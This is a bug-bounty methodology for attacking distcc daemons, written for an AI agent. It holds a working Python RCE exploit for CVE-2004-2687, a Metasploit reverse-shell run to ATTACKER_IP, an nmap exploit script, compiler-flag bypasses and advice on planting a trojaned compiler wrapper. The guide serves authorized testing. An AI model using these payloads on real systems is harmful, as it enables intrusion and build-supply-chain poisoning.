---
technology: "distcc"
kind: bug-bounty-methodology
audience: ai-agent
family: network-services
version: 1.1
source: "upstream-built methodology (v1.0, corpus-grounded at zero chains); v1.1 deepened to the FastAPI standard 2026-12-03"
last-refresh: 2026-12-03
provenance: "corpus-grounded at zero chains (command-context gate 2026-11-12: every 'distcc/3632' match in the corpus is digit noise — temp filenames, counters, a Postfix ESMTP id, hex tails; no writeup attacks distcc) — so this methodology is upstream-built by design, per the thin-first-class standing rule. Sources: MITRE CVE-2004-2687 record; distcc official security notes (doc/web/security.html); metasploit-framework exploit/unix/misc/distcc_exec.rb (wire format, sh -c payload, RPORT 3632, DisclosureDate 2002-02-01); distcc doc/protocol-3.txt (DIST/CDIR/ARGC/ARGV/NFIL/NAME/FILE/LINK/DOTD); distccd(1) man page (--allow/--listen/--user/--log-* options, DISTCC_CMDLIST); nmap-service-probes DistCCD probe entry. Companion overview: [[distcc|distcc]]. Supplement (2026-11-13) rewritten from HackTricks (src/network-services-pentesting/3632-pentesting-distcc.md), CC BY-NC 4.0, accessed 2026-11-13 — flag semantics re-verified against the current distccd(1) source and the distcc-cve2004-2687.nse script. Enrichment pass (2026-12-03): deepened to the FastAPI exemplar standard (noise/scope discipline, per-phase preconditions/decision-points/evidence, VULNERABLE/SECURE configuration pairs, verified CVE quick table, coverage closeout, References). Re-verified against distccd(1) (man.archlinux.org, flag semantics incl. --enable-tcp-insecure independence from --with-auth, silent TCP close on --allow miss, DISTCC_CMDLIST_NUMWORDS default 1); distcc.org security notes; Red Hat Bugzilla 1660406 (CVE-2004-2687 recharacterized as too-permissive default IP whitelist, fixed 3.3.0); Debian tracker CVE-2004-0601 (64-bit --allow bypass < 2.16). No current-year distcc advisory exists; the model is unchanged by design."
---

# distcc bug bounty methodology

Target model: distccd on TCP/3632, plaintext, no protocol authentication. Every command you cause runs as the
daemon's unprivileged user (nobody/distcc or --user). This is command execution on a build machine — authorization
must be explicit, and note that even nmap's version probe causes a compile on the target. Version gates matter:
distcc 2.x executes arbitrary argv (CVE-2004-2687); 3.0+ refuses to start without --allow.

## Triage table

| Surface | Gate | Pre-auth? | Payoff |
|---|---|---|---|
| Service detection (nmap DistCCD probe) | 3632 open | yes | distccd v1 identification, GCC version leak via SOUT — Info |
| Arbitrary argv execution | 2.x daemon, or 3.x with permissive --allow | yes | RCE as unprivileged user — Critical |
| DISTCC_CMDLIST bypass attempts | cmdlist set to compilers only | yes | Compiler-flag abuse (gcc is hostile-input-unsafe per project notes) — Medium |
| MITM job tampering | network position on client→server path | n/a | Poisoned object files / source disclosure — High |
| Config recon | shell or file read on host | n/a | --allow ranges, listen binding, log paths — post-exp |

**Priority order on a fresh target:** Phase 0 (one probe to confirm the listener and its generation) → Phase 1 (the hand-rolled proof, run once, where the proof *is* the execution) → Phase 3 gate analysis only if the job is refused → Phase 2 weaponization and Phase 4 post-exploitation when a shell is in scope. The single most load-bearing fact in this file: **there is no low-impact distcc test.** nmap's `-sV`, metasploit's `check`, and the NSE script all submit a real compile job that the daemon executes on the target — detection and exploitation are the same action at different payloads. Treat every interaction as a state-changing action that needs explicit authorization, and read the severity straight off the generation and the listener config: a 2.x daemon (or a 3.x with `--enable-tcp-insecure` / a wide `--allow`) is pre-auth RCE as the service user; a locked 3.3+ daemon that refuses you is a config review, not an exploit.

### Noise and scope discipline (what NOT to do at volume)

- **One job per question.** The protocol has no read-only verb — every packet you send is a compile the daemon runs as its service user. Do not loop the raw-socket proof, do not `-sV` a whole /24 of dev hosts to "find distcc," and do not let a framework auto-run `check` across a target list. One connection, one job, saved transcript.
- **Do not fuzz the wire.** Malformed `ARGC`/`ARGV` length fields can wedge a worker or the daemon; protocol fuzzing is an unscoped DoS. The length-prefix frame is documented (protocol-3.txt) — build correct frames, never random ones.
- **Use the output channel, not the file channel.** Prove execution by reading your command's stdout from `SOUT`, not by writing to the target filesystem. If a staged file is unavoidable, drop one marker inside the daemon's temp dir and remove it; never touch paths outside it.
- **The compiler is a weapon even when `sh` is blocked.** A cmdlist- or masquerade-restricted daemon still runs `gcc`/`cc` with your flags and source — a `-o` traversal or a build-time `-fplugin` is a real side effect on the host. Gate it like any write action and get it in scope first.

## Phase 0 — Detect

```bash
nmap -p 3632 -sV 198.51.100.30
# 3632/tcp open  distccd v1
```

nmap's version detection carries a dedicated **DistCCD** probe: it transmits
`DIST00000001ARGC00000005ARGV00000002ccARGV00000002-cARGV00000006nmap.cARGV00000002-oARGV00000006nmap.oDOTI00000000`
and matches the `DONE00000001 STAT... SERR... SOUT... DOTO...` reply; one match rule extracts the `GCC: <version>`
string from SOUT, so a successful `-sV` both fingerprints the daemon and discloses the build compiler. Understand
what this probe does: it submits a compile job. Treat it as the lightest possible interaction — one job, `cc
-c nmap.c`, no filesystem persistence beyond distccd's temp dir.

A listener that answers is either 2.x (no --allow concept enforcement — vulnerable generation) or 3.x explicitly
configured with --allow. If the port is filtered to you but you hold a foothold inside the allowed CIDR, re-run
detection from there.

**Precondition:** 3632/tcp reachable from your position, or a foothold inside the daemon's `--allow` range.
**Decision point:** a `DONE...` reply means the daemon is in play and you proceed to Phase 1; a bare RST/timeout *to you specifically* while others see the port open is an `--allow` miss per the man page (the daemon "rejects unauthorized connections by closing the TCP connection immediately" and logs the warning server-side, sending nothing to the client) — re-test from inside scope (Phase 3), do not conclude "closed." **Evidence to capture:** the full `-sV` line (`3632/tcp open distccd v1`), and if the match rule fires, the `GCC: <version>` string lifted out of SOUT — that compiler banner is an Info-grade disclosure on its own and dates the host. Record the timestamp and your source IP, because the probe caused a compile the target's logs will show.

## Phase 1 — Prove execution with a raw socket (no framework)

The metasploit module's check logic is three packets over one TCP connection — replicate it by hand for a
minimal-footprint proof. Lengths in the ARGV tokens are hex, 8 digits; the `#` argument makes everything after it a
comment so the job still smells like a compile:

```bash
python3 - <<'EOF'
import socket
args = [b"sh", b"-c", b"id > /tmp/proof 2>&1; id", b"#", b"-c", b"main.c", b"-o", b"main.o"]
req  = b"DIST00000001" + b"ARGC%08x" % len(args)
for a in args:
    req += b"ARGV%08x" % len(a) + a
req += b"DOTI0000000A0123456789\n"
s = socket.create_connection(("198.51.100.30", 3632), timeout=10)
s.sendall(req)
data = s.recv(65535)
print(data[:400])   # expect DONE00000001 STAT00000000 SERR... SOUT<your output> DOTO...
EOF
```

Read the reply structurally: `DONE` + protocol version, `STAT` (exit status — 00000000 is success), then length-
prefixed `SERR` and `SOUT` (your command's output — the built-in exfil channel), then `DOTO`. Command output in
SOUT is proof-of-execution; save the transcript as the finding artifact. If the connection closes with no DONE, a
3.x daemon or DISTCC_CMDLIST policy refused the job — see Phase 3.

**Precondition:** Phase 0 confirmed a `DONE`-answering daemon. **What to capture:** the exact request frame you sent, the raw reply bytes (a hexdump is fine) showing `DONE00000001 STAT00000000` and the `SOUT` block carrying your `id` output, plus timestamp and source IP — that single transcript *is* the finding. **Three-way decision on the reply:**

- `DONE` + `STAT00000000` + your command output in SOUT → **confirmed pre-auth RCE** as the service user → Phase 2 (weaponize if scoped) / Phase 5 (report).
- A protocol reply that *refuses the job* (answers, but no execution / nonzero STAT with a masquerade or cmdlist error) → network authorization passed, the **executable name** was rejected → Phase 3 bypass surface, not "patched."
- A bare EOF with nothing sent back → **`--allow` miss** (the silent-close behavior) → re-test from an allowed position before concluding anything.

## Phase 2 — The metasploit chain

exploit/unix/misc/distcc_exec is the canonical weaponized version of Phase 1 (cmd-stage payloads; the module pins
RPORT 3632 and its check sends `sh -c echo <random>` and greps SOUT for the marker):

```text
use exploit/unix/misc/distcc_exec
set RHOSTS 198.51.100.30
set PAYLOAD cmd/unix/reverse_bash        # any of the generic/sh/perl/ruby/bash/telnet/openssl cmd payloads
set LHOST ATTACKER_IP
run
# "Remote code execution via distcc confirmed" from check; shell arrives as the distccd/nobody user
```

Post-shell immediately establish who you are: `id; uname -a; cat /proc/self/cgroup`. A root-started distccd drops
to nobody/distcc before serving, so privesc is the next phase, not the exploit.

**Scope note:** the module's `check` is itself an execution (`sh -c echo <rand>`); a bulk `check` across an `RHOSTS`
list is a burst of real compile-jobs on every live daemon — set a single `RHOST`. **Evidence:** save the module
output showing "Remote code execution via distcc confirmed", plus the `id` / `uname -a` / cgroup output from the
session; that banner proves the service account and the host, and the cgroup line tells you whether you landed in a
container (changes the privesc map in Phase 4).

## Phase 3 — Gate analysis (why Phase 1 failed) and bypass surface

- **3.0+ startup enforcement**: distccd exits at startup with no --allow; a live daemon means an admin chose to
  open it — enumerate the allowed ranges from the process line and environment: `ps auxww | grep distccd`,
  `/etc/default/distcc` or the init/systemd unit (DISTRCC_ARGS-style option lists live there on distro packages).
- **DISTCC_CMDLIST**: when the env var is set (distro init scripts source /etc/distcc/commands.allow.sh), distccd
  serves only programs named in the list. Critical mechanism detail for bypass: it matches only the **last
  `DISTCC_CMDLIST_NUMWORDS` words** of the command, **default 1** — i.e. just the compiler basename — so the gate
  answers "is `argv[0]`'s tail in the list," not "are these flags safe." The project's own security notes refuse to
  call this a security boundary — gcc/cc with attacker-chosen flags and source is not hostile-input-safe. Practical
  surface: `-o` paths with traversal (`ARGV ... -o ../../path`), `-plugin`/`-fplugin`, preprocessor macros executing
  at build time, `ccache` wrappers in the list (the nmap probe even matches a ccache temp-dir error). Treat "cmdlist
  blocks my sh" as a filter to study, not a wall: `sh` is rejected, but a `cc`-named job with hostile flags passes.
- **--user**: a nonstandard service account in the process line usually means curated build tooling in its HOME —
  inventory it for privesc (SSH keys to the build orchestrator, writable CI configs, cron'd build scripts).

## Configuration failure modes — the VULNERABLE/SECURE pairs

distcc has no application code you audit; its failure modes live in how distccd is invoked and how clients are
pointed at it. These are the config pairs to recognise in a process line (`ps auxww | grep distccd`), an init/systemd
unit, or a developer's environment. Reading them off the host *is* the finding — no exploitation needed.

**Daemon transport and exposure:**

```bash
# VULNERABLE — TCP to the world, masquerade restriction OFF, broad service user
distccd --daemon --allow 0.0.0.0/0 --port 3632 --enable-tcp-insecure
#                       ^ any source               ^ masquerade check OFF: argv[0] runs as-is = RCE

# SECURE — SSH transport (authenticated + encrypted), or TCP narrowed to the build hosts,
#          masquerade left ON (3.3+ default), dropped to a dedicated account, bound to the internal NIC
distccd --daemon --allow 198.51.100.0/28 --listen 198.51.100.10 --user distcc
#   clients reach it over SSH as DISTCC_HOSTS="@buildhost/22,lzo" — never raw tcp
```

**Allowlist breadth** (the most common real finding on a 3.x daemon):

```bash
# VULNERABLE — --allow-private trusts every RFC1918 subnet (10/8, 192.168/16, 172.16/12, 127/8);
#              any internal foothold can compile
distccd --daemon --allow-private
# SECURE — only the exact build-client addresses, nothing wider
distccd --daemon --allow 198.51.100.11 --allow 198.51.100.12
```

**The cmdlist is a filter, not a wall** (set by distro init via `/etc/distcc/commands.allow.sh`):

```text
# DISTCC_CMDLIST restricts executed programs to list entries — but only the last
# DISTCC_CMDLIST_NUMWORDS words are matched (default 1 = the compiler basename),
# so the gate checks "is argv[0] basename listed", never "are these flags safe":
#   blocked:  sh -c id                                   (sh not in list)
#   served:   cc -o ../../tmp/x -fplugin=./evil.so a.c   (cc IS in list — flags unchecked)
# The project's own security notes: do not rely on this — gcc is not hostile-input-safe.
```

Note on `--enable-tcp-insecure`: the man page is explicit that it is **independent of `--with-auth`/`--auth`** — its
presence alone turns the masquerade check off and "opens distcc up to executing arbitrary code" (it exists mainly for
the test suite). Its appearance in a live process line recreates the 2.x exposure on a current binary.

## Phase 4 — Post-exploitation specific to a compile farm

- **Temp artifacts**: each job stages source and objects under the daemon's temp dir (nmap's ccache match rule
  references /usr/share/distcc/.ccache paths on some setups) — previous clients' source may still be there:
  credential-bearing build scripts, proprietary source (report as data exposure).
- **Logs**: `--log-file FILE` (or syslog by default; `--log-stderr` only when run non-inetd/debug per the man
  page) recorded your jobs including argv — note the log path from the process line and expect the client's
  job source to have transited unencrypted TCP (passive-disclosure finding for the report).
- **Build-supply-chain pivot**: with code execution as the daemon, plant a compiler wrapper earlier in PATH than
  the real cc if the environment allows, or target the SSH-based transport configs (~/.ssh for the per-user SSH
  mode) — one trojaned server poisons every object it returns.
- **The client side**: DISTCC_HOSTS on developer workstations names other servers — follow the farm.

## Phase 5 — Reporting anchors

- Pre-auth command execution via compile-job argv (CVE-2004-2687 for 2.x daemons; the project's own security
  notes are the citation for "anyone who can connect") — Critical, with the SOUT transcript attached.
- Unencrypted transport: passive source disclosure + active job tampering (official security notes) — Medium.
- Permissive --allow (0.0.0.0/0 or broad CIDR) on 3.x — the config finding that recreates the 2.x exposure.
- Tools used in this file, in prose: nmap version detection (DistCCD probe), a raw python socket for the
  hand-rolled proof, metasploit's distcc_exec module for the weaponized chain.

## Supplement (2026-11-13): the 3.3 masquerade gate, refusal diagnostics, and the NSE exploit

Rewritten from HackTricks (src/network-services-pentesting/3632-pentesting-distcc.md), CC BY-NC 4.0, accessed 2026-11-13; every flag below re-verified against the current `distccd(1)` manual (distcc master) and the nmap script source before writing.

### distcc 3.3+: TCP mode only runs masqueraded compilers by default

Since distcc 3.3, a daemon in TCP mode executes **only binaries that appear as masquerade links under the distcc compiler directory** (`/usr/lib/distcc` — the same masquerading scheme distcc(1) documents for clients). The `sh` primitive from Phase 1 therefore dies on any current-generation daemon *by default*, not because someone configured DISTCC_CMDLIST. Two consequences:

- The server option `--enable-tcp-insecure` turns the masquerade check **off** — the manual's own words: it "opens distcc up to executing arbitrary code" and exists mainly for the test suite. Its presence in a process line (`ps auxww | grep distccd`) recreates the 2.x exposure exactly.
- Refusals are now diagnosable in two flavors. Per the manual, connections from addresses that fail the `--allow` check are rejected **by closing the TCP connection immediately, with nothing sent to the client** — a bare EOF right after your request is an allowlist miss, not a patched daemon. A daemon that answers with a protocol response but refuses the job instead means network authorization passed and the *executable name* was rejected (masquerade check or DISTCC_CMDLIST). Distinguish these before writing "not vulnerable": re-test from an allowed network position when scope permits.

Two more verified flags for the gate analysis: `--allow-private` widens `--allow` to the RFC1918 ranges plus loopback (10.0.0.0/8, 192.168.0.0/16, 172.16.0.0/12, 127.0.0.0/8) — its presence means the daemon trusts every internal subnet; and `--auth` enables GSS-API mutual authentication, but only when the binary was built `--with-auth` (the accompanying `--blacklist`/`--whitelist` files gate by Kerberos principal). An `--auth` daemon is the one deployment where IP-position attacks genuinely stop.

### The nmap NSE exploit (one-shot verification)

nmap ships a dedicated exploit script, `distcc-cve2004-2687`, which performs the CONNECT-shaped request from Phase 1 (`sh -c '<cmd>' # -c main.c -o main.o`) and reports VULNERABLE with the command output:

```bash
nmap -p 3632 198.51.100.30 --script distcc-cve2004-2687 --script-args="distcc-cve2004-2687.cmd='id'"
```

The command argument defaults to `id`. Naming trap: the script's own header comment (and therefore some docs pages) still shows the **old** script name `distcc-exec` in its example line — the argument prefix that actually works is the script's registered name, `distcc-cve2004-2687.cmd` (the code reads `SCRIPT_NAME .. '.cmd'`). Like metasploit's `check`, this is an intrusive confirmation — it executes a command to prove the finding.

## Verified CVE quick table

distcc is a small, stable codebase; the exposure is design (no protocol authentication), not a stream of memory bugs. **There is no current-year distcc advisory — the model has not changed, which is precisely the point.** The two verified records both predate the modern defaults and are one-line context only:

| CVE | Affected | Problem | Gate / fix |
|---|---|---|---|
| CVE-2004-2687 | distcc 2.x in TCP mode, access not restricted | Compilation-job argv executed with no authorization check — pre-auth RCE as the distccd user | Default IP-whitelist tightened in 3.3.0 (Red Hat recharacterization); 3.0+ exits without `--allow`; 3.3+ masquerade-only in TCP mode |
| CVE-2004-0601 | distcc < 2.16 on 64-bit platforms | `--allow` IP access control misapplied on 64-bit builds → allowlist bypass | 2.16 |

Everything newer is a **configuration** finding that recreates CVE-2004-2687's effect on a current daemon: `--enable-tcp-insecure` in the process line (masquerade check off), a wide `--allow` / `--allow-private`, or a 2.x binary still in service. Report those as misconfiguration with the SOUT proof attached, **not** as a new CVE — and do not cite a "distcc 3.x RCE CVE," because none exists. A modern daemon running your job means an admin opened it; the config is the finding.

## Coverage closeout — falsifiable claims

Frame distcc coverage as claims you tried to disprove and could not. A ticked checklist is not evidence; a job the daemon refused three different ways, each one diagnosed, is. For each claim record the method, the exact frame sent, the reply, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| An unauthenticated peer can make the daemon run a non-compiler command | every `sh -c` job dies **and** you confirmed it died on the masquerade/cmdlist check (a protocol reply, no execution), not on an `--allow` miss you could bypass from inside scope |
| A broad `--allow` lets any internal host compile | the process line shows exact build-client addresses only — no `--allow-private`, no `0.0.0.0/0` |
| `--enable-tcp-insecure` is set, recreating the 2.x exposure | the flag is absent from `ps auxww` output and the init/systemd unit |
| The cmdlist filter can be escaped via compiler flags | a `cc`-named job with a `-o` traversal / `-fplugin` is refused or sandboxed (rare — usually it is served, so this claim usually *proves*) |
| Build traffic crosses a segment an attacker can read | the transport is SSH (`@host` in `DISTCC_HOSTS`), or the segment is one you have no authorized tap on — TCP mode is plaintext, so a network position is passive source disclosure + active job tampering (distccd BUGS section) |
| The daemon is the vulnerable 2.x generation | the banner/behaviour is 3.3+ with masquerade on and `--allow` enforced |

The two claims you usually cannot close from outside: whether a refusing daemon is truly a locked 3.x versus a 2.x you simply cannot reach (re-test from an allowed position before writing "not vulnerable"), and plaintext-on-the-wire when you have no authorized tap on the build segment — name that as a deployment property for the customer to verify, not an application guarantee.

## References

- MITRE / NVD — CVE-2004-2687 — https://nvd.nist.gov/vuln/detail/CVE-2004-2687
- Red Hat Bugzilla 1660406 — CVE-2004-2687 recharacterized as "TCP mode has too permissive default IP address whitelist", fixed in distcc 3.3.0 — https://bugzilla.redhat.com/show_bug.cgi?id=1660406
- Debian security tracker — CVE-2004-0601 (64-bit `--allow` access-control bypass, < 2.16) — https://security-tracker.debian.org/tracker/CVE-2004-0601
- distcc official security notes (anyone who can connect runs commands as the distccd user; DISTCC_CMDLIST is not a security boundary; client/server mutual trust) — https://www.distcc.org/security.html
- distccd(1) manual — flag semantics: masquerade-only since 3.3, `--enable-tcp-insecure` (independent of `--with-auth`), `--allow`/`--allow-private`, `--listen`/`--user`, `--auth`/`--blacklist`/`--whitelist`, DISTCC_CMDLIST / DISTCC_CMDLIST_NUMWORDS (default 1), silent TCP close on unauthorized connection, BUGS (TCP spoofing / traffic observation) — https://man.archlinux.org/man/distccd.1.en.txt
- Metasploit `exploit/unix/misc/distcc_exec` (wire format, `sh -c` payload, RPORT 3632, `check`) — https://www.rapid7.com/db/modules/exploit/unix/misc/distcc_exec/
- distcc protocol-3 specification and source (DIST/ARGC/ARGV/DOTI/DONE/STAT/SERR/SOUT/DOTO) — https://github.com/distcc/distcc
- "Exploit in distcc (got compromised ;()" — distcc-list thread, 2004-08 (cited in the CVE record) — https://lists.samba.org/archive/distcc/2004q3/002564.html
